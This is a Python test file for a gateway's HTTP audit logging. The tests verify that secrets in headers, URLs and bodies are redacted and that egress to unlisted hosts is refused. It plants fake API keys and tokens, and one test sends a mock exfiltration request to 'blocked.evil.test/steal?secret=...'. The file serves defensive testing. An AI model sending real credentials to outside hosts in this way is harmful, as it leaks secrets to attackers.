"""M17-08: Gateway HTTP audit records, secret-free (REQ-INT-017, REQ-INT-018)."""

from __future__ import annotations

import base64
import json
import urllib.error
import uuid
from dataclasses import dataclass

import pytest
from app.store import DEFAULT_ORG_ID, MemoryStore
from app.store import audit as store_audit

from gateway.audit import (
    REDACTED,
    build_http_audit_record,
    is_sensitive_header,
    redact_body,
    redact_url,
    strip_sensitive_headers,
)
from gateway.http import EgressConfig, EgressDeniedError, EgressHTTPClient


@dataclass
class _FakeResponse:
    status: int
    body: bytes = b'{"ok": true}'


def test_flag_off_by_default_writes_no_audit_records():
    store = MemoryStore()
    called = []
    cfg = EgressConfig.from_mapping({"domainAllowList": ["api.datadoghq.com"]})
    assert cfg.enable_audit_logging is False

    client = EgressHTTPClient(
        cfg,
        transport=lambda m, u, **kw: _FakeResponse(status=200),
        audit_store=store,
        org_id=DEFAULT_ORG_ID,
        integration_key="datadog",
    )
    resp = client.get("https://api.datadoghq.com/api/v1/series?query=cpu")
    assert resp.status == 200
    assert client.audit_records == ()
    assert store_audit.list_audit_events(store, DEFAULT_ORG_ID) == []
    assert called == []


def test_flag_explicitly_false_writes_no_audit_records():
    written: list[dict] = []
    cfg = EgressConfig.from_mapping({
        "domainAllowList": ["api.github.com"],
        "enableAuditLogging": False,
    })
    client = EgressHTTPClient(
        cfg,
        transport=lambda m, u, **kw: _FakeResponse(status=200),
        audit_writer=written.append,
        org_id=DEFAULT_ORG_ID,
    )
    client.get("https://api.github.com/repos/acme/app")
    assert written == []
    assert client.audit_records == ()


def test_flag_on_records_every_request_with_all_required_fields_in_m06_store():
    store = MemoryStore()
    org_id = str(uuid.uuid4())
    cfg = EgressConfig.from_mapping({
        "domainAllowList": ["api.datadoghq.com"],
        "enableAuditLogging": True,
    })
    client = EgressHTTPClient(
        cfg,
        transport=lambda m, u, **kw: _FakeResponse(status=201),
        audit_store=store,
        org_id=org_id,
        integration_key="datadog-prod",
    )

    resp = client.post(
        "https://api.datadoghq.com/api/v2/logs/events/search?api_key=dd-secret&limit=10",
        data=json.dumps({"query": "service:orders-sync", "limit": 10}).encode(),
        headers={"Content-Type": "application/json"},
    )
    assert resp.status == 201

    assert len(client.audit_records) == 1
    rec = client.audit_records[0]
    assert rec["audit"] is True
    assert rec["method"] == "POST"
    assert rec["url"] == f"https://api.datadoghq.com/api/v2/logs/events/search?api_key={REDACTED}&limit={REDACTED}"
    assert "dd-secret" not in rec["url"]
    assert rec["body"] == '{"limit": 10, "query": "service:orders-sync"}'
    assert rec["status"] == 201
    assert rec["integration_key"] == "datadog-prod"
    assert rec["outcome"] == "applied"
    assert rec["ts"].endswith("+00:00")
    assert rec["org_id"] == org_id

    rows = store_audit.list_audit_events(store, org_id)
    assert len(rows) == 1
    row = rows[0]
    assert row["org_id"] == org_id
    assert row["category"] == "gateway"
    assert row["activity_type"] == "http_request"
    assert row["actor_type"] == "system"
    assert row["integration_key"] == "datadog-prod"
    assert row["outcome"] == "applied"
    assert row["payload"]["audit"] is True
    assert row["payload"]["method"] == "POST"
    assert row["payload"]["status"] == 201
    assert row["payload"]["url"] == rec["url"]
    assert row["payload"]["body"] == rec["body"]


def test_omit_audit_body_option_omits_body():
    cfg = EgressConfig.from_mapping({
        "domainAllowList": ["api.sentry.io"],
        "enableAuditLogging": True,
        "omitAuditBody": True,
    })
    client = EgressHTTPClient(
        cfg,
        transport=lambda m, u, **kw: _FakeResponse(status=200),
        org_id=DEFAULT_ORG_ID,
        integration_key="sentry",
    )
    client.post("https://api.sentry.io/api/0/issues/", data=b'{"query": "is:unresolved"}')
    assert len(client.audit_records) == 1
    assert client.audit_records[0]["body"] is None


def test_secrets_in_headers_url_and_body_never_appear_in_audit_record(monkeypatch):
    env_secret = "xoxb-998877665544-112233445566-AbCdEfGhIjKlMnOpQrStUvWx"
    monkeypatch.setenv("SLACK_BOT_TOKEN", env_secret)
    env_secret_b64 = base64.b64encode(env_secret.encode()).decode()
    env_secret_rev = env_secret[::-1]

    planted = {
        "auth_bearer": "super-secret-bearer-token-98765",
        "cookie_val": "sess_live_abcdef1234567890",
        "x_api_key": "dd_api_secret_00112233445566",
        "x_auth_token": "custom_x_auth_token_998877",
        "url_pass": "embedded_url_password_123",
        "query_token": "qs_secret_token_556677",
        "json_pw": "my_db_password_xyz",
        "slack_token": env_secret,
        "slack_app": "xapp-1-A0123456789-9999999999999-abcdef1234567890abcdef1234567890",
        "anthropic": "sk-ant-api03-abcdefghijklmnop1234567890",
        "openai": "sk-proj-abcdefghijklmnop1234567890",
        "cursor": "crsr_abcdefghijklmnop1234567890",
        "jwt": "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.abcdefghijklmnop1234567890",
        "gh_pat": "ghp_1234567890abcdefghijklmnopqrstuvwxyz",
        "aws_key": "AKIAIOSFODNN7EXAMPLE",
        "env_b64": env_secret_b64,
        "env_rev": env_secret_rev,
    }

    store = MemoryStore()
    cfg = EgressConfig.from_mapping({
        "domainAllowList": ["api.example.com"],
        "enableAuditLogging": True,
    })
    client = EgressHTTPClient(
        cfg,
        transport=lambda m, u, **kw: _FakeResponse(status=200),
        audit_store=store,
        org_id=DEFAULT_ORG_ID,
        integration_key="example",
    )

    body_payload = {
        "service": "orders-sync",
        "password": planted["json_pw"],
        "nested": {
            "note": (
                f"tokens: {planted['slack_token']} {planted['slack_app']} "
                f"{planted['anthropic']} {planted['openai']} {planted['cursor']} "
                f"{planted['jwt']} {planted['gh_pat']} {planted['aws_key']} "
                f"b64={planted['env_b64']} rev={planted['env_rev']} "
                f"echo={planted['auth_bearer']} cookie={planted['cookie_val']}"
            ),
            "client_secret": "should-never-leak-client-secret",
        },
    }

    client.post(
        f"https://svc:{planted['url_pass']}@api.example.com/v1/query?token={planted['query_token']}&key={planted['x_api_key']}",
        data=json.dumps(body_payload).encode(),
        headers={
            "Authorization": f"Bearer {planted['auth_bearer']}",
            "Cookie": f"session={planted['cookie_val']}; theme=dark",
            "X-Api-Key": planted["x_api_key"],
            "X-Auth-Token": planted["x_auth_token"],
            "Content-Type": "application/json",
        },
    )

    rec = client.audit_records[0]
    rows = store_audit.list_audit_events(store, DEFAULT_ORG_ID)
    assert len(rows) == 1

    serialised = json.dumps(rec) + "\n" + json.dumps(rows[0])
    for name, secret in planted.items():
        assert secret not in serialised, f"leaked {name} in audit record"
    assert "should-never-leak-client-secret" not in serialised
    assert "orders-sync" in rec["body"]


def test_strip_sensitive_headers_removes_auth_cookie_x_token_and_secret_values():
    cleaned = strip_sensitive_headers({
        "Authorization": "Bearer secret-1234",
        "Proxy-Authorization": "Basic dXNlcjpwYXNz",
        "Cookie": "sid=abc123456",
        "Set-Cookie": "sid=abc123456; HttpOnly",
        "X-Api-Key": "k-12345",
        "X-Custom-Token": "tok-12345",
        "X-Datadog-App-Key": "app-12345",
        "X-Request-Id": "req-42",
        "X-Accidental-Leak": "sk-ant-api03-abcdefghijklmnop1234567890",
        "Content-Type": "application/json",
    })
    assert cleaned == {
        "X-Request-Id": "req-42",
        "Content-Type": "application/json",
    }
    assert is_sensitive_header("Authorization")
    assert is_sensitive_header("Cookie")
    assert is_sensitive_header("X-Vault-Token")
    assert not is_sensitive_header("Content-Type")


def test_egress_refusal_and_http_errors_record_outcomes_when_audit_on():
    store = MemoryStore()
    cfg = EgressConfig.from_mapping({
        "domainAllowList": ["api.allowed.test"],
        "enableAuditLogging": True,
    })

    def _failing_transport(method: str, url: str, **kwargs):
        if "404" in url:
            raise urllib.error.HTTPError(url, 404, "Not Found", {}, None)
        raise urllib.error.HTTPError(url, 503, "Service Unavailable", {}, None)

    client = EgressHTTPClient(
        cfg,
        transport=_failing_transport,
        audit_store=store,
        org_id=DEFAULT_ORG_ID,
        integration_key="allowed-svc",
    )

    with pytest.raises(EgressDeniedError):
        client.get(
            "https://blocked.evil.test/steal?secret=topsecret",
            headers={"Authorization": "Bearer hidden-blocked-secret"},
        )

    with pytest.raises(urllib.error.HTTPError):
        client.get("https://api.allowed.test/404")

    with pytest.raises(urllib.error.HTTPError):
        client.get("https://api.allowed.test/503")

    rows = store_audit.list_audit_events(store, DEFAULT_ORG_ID)
    assert len(rows) == 3

    assert rows[0]["outcome"] == "not_applied"
    assert rows[0]["payload"].get("status") is None
    assert "topsecret" not in json.dumps(rows[0])
    assert "hidden-blocked-secret" not in json.dumps(rows[0])

    assert rows[1]["outcome"] == "not_applied"
    assert rows[1]["payload"]["status"] == 404

    assert rows[2]["outcome"] == "unknown"
    assert rows[2]["payload"]["status"] == 503


def test_store_audit_writer_requires_org_id():
    store = MemoryStore()
    cfg = EgressConfig.from_mapping({
        "domainAllowList": ["api.example.com"],
        "enableAuditLogging": True,
    })
    client = EgressHTTPClient(
        cfg,
        transport=lambda m, u, **kw: _FakeResponse(status=200),
        audit_store=store,
        integration_key="example",
    )
    with pytest.raises(ValueError, match="org_id"):
        client.get("https://api.example.com/health")


def test_redact_url_and_body_helpers():
    assert redact_url("https://user:pw@api.example.com/path?a=1&token=xyz#sk-ant-1234567890abcdef") == (
        f"https://{REDACTED}@api.example.com/path?a={REDACTED}&token={REDACTED}#{REDACTED}"
    )
    raw = redact_body("Authorization: Bearer my-secret-token-value\nhello world")
    assert raw is not None
    assert "my-secret-token-value" not in raw
    assert "hello world" in raw
    rec = build_http_audit_record(
        method="get",
        url="https://api.example.com/v1?x=1",
        status=200,
        integration_key="example",
        outcome="applied",
        org_id=DEFAULT_ORG_ID,
    )
    assert rec["audit"] is True
    assert rec["method"] == "GET"
    assert rec["org_id"] == DEFAULT_ORG_ID
